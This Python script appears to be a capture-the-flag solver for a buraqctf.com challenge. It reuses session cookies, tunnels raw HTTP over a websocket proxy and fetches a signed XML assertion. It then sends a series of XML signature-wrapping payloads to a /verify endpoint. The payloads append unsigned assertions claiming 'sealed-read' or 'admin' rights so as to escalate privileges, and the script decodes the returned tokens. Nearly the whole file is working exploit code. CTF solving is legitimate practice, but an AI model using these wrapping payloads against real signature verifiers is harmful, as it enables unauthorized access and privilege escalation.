import asyncio, http.cookiejar, json, os, sys, base64
import websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1]

async def do_req(method, path, body=None):
    for attempt in range(5):
        try:
            url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
            cookie = get_cookies()
            headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
            async with websockets.connect(url, additional_headers=headers, max_size=None,
                                           ping_interval=None, close_timeout=5, open_timeout=15) as ws:
                if body is not None:
                    data = json.dumps(body)
                    raw = (f'{method} {path} HTTP/1.1\r\nHost: l\r\n'
                           f'Content-Type: application/json\r\n'
                           f'Content-Length: {len(data.encode("utf-8"))}\r\n'
                           f'Connection: close\r\n\r\n{data}')
                else:
                    raw = f'{method} {path} HTTP/1.1\r\nHost: l\r\nConnection: close\r\n\r\n'
                await ws.send(raw.encode('utf-8'))
                resp = b''
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except:
                    pass
                s = resp.decode('utf-8', errors='replace')
                if '\r\n\r\n' in s:
                    h, b = s.split('\r\n\r\n', 1)
                    return int(h.split(' ', 2)[1]), b
                if s:
                    return 0, s
                raise Exception("empty")
        except Exception as e:
            if attempt < 4:
                await asyncio.sleep(2)
            else:
                return -1, str(e)

async def main():
    # Get assertion
    s, b = await do_req('POST', '/assertion', {})
    xml = json.loads(b)['xml']
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    ns = 'urn:archive:entitlements'
    
    # Try to manipulate the kind field through XML
    tests = [
        # Add Kind element to the unsigned assertion
        ("Kind+Right", f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion><Kind>entitlement</Kind><Right>sealed-read</Right></Assertion></Envelope>'),
        
        # Use namespace prefix for elements
        ("ns-Role", f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion xmlns="{ns}"><Role>sealed-read</Role></Assertion></Envelope>'),
        
        # Try Right element directly in assertion (ent namespace)
        ("Right-ent", f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion><Right xmlns="{ns}">sealed-read</Right></Assertion></Envelope>'),
        
        # Maybe the verifier/consumer looks at different namespaced elements
        # Try the entitlement namespace on Role
        ("ent-Role", f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion><Role xmlns="{ns}">sealed-read</Role></Assertion></Envelope>'),
        
        # Maybe the signed assertion bytes need to include the namespace?
        # Actually, let me check - does the signed assertion have the right element name?
        # The signed bytes are from ET.tostring(assertion, encoding='utf-8')
        # The assertion is <Assertion Id="..."><Role>reader</Role></Assertion>
        
        # What if I forge an assertion that serializes to include entitlement info?
        # Can't because I don't know the HMAC key.
        
        # What about the Signature Reference - can I make it point to a Rights element?
        ("ref-rights", f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Rights Id="rights1" xmlns="{ns}"><Right>sealed-read</Right></Rights><Signature Reference="#{aid}">{sig}</Signature></Envelope>'),
    ]
    
    for name, xml_test in tests:
        await asyncio.sleep(0.5)
        s, b = await do_req('POST', '/verify', {'xml': xml_test})
        if s == 200:
            data = json.loads(b)
            token = data.get('identity', data.get('entitlement', ''))
            if '.' in token:
                payload_b64 = token.split('.')[0] + '=='
                payload = base64.b64decode(payload_b64).decode()
                print(f'{name}: {payload}')
                # Check all keys in response
                for k, v in data.items():
                    if k != 'identity':
                        print(f'  extra key: {k}={v}')
            else:
                print(f'{name}: {data}')
        else:
            print(f'{name}: [{s}] {b[:200]}')
    
    # What if /verify produces BOTH identity and entitlement?
    # Let me check if the response has more fields
    full_wrapped = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
                    f'<Signature Reference="#{aid}">{sig}</Signature>'
                    f'<Assertion><Role>admin</Role></Assertion>'
                    f'<Rights xmlns="{ns}"><Right>sealed-read</Right></Rights></Envelope>')
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/verify', {'xml': full_wrapped})
    if s == 200:
        data = json.loads(b)
        print(f'\nFull wrapped response keys: {list(data.keys())}')
        print(f'Full response: {json.dumps(data)}')

asyncio.run(main())
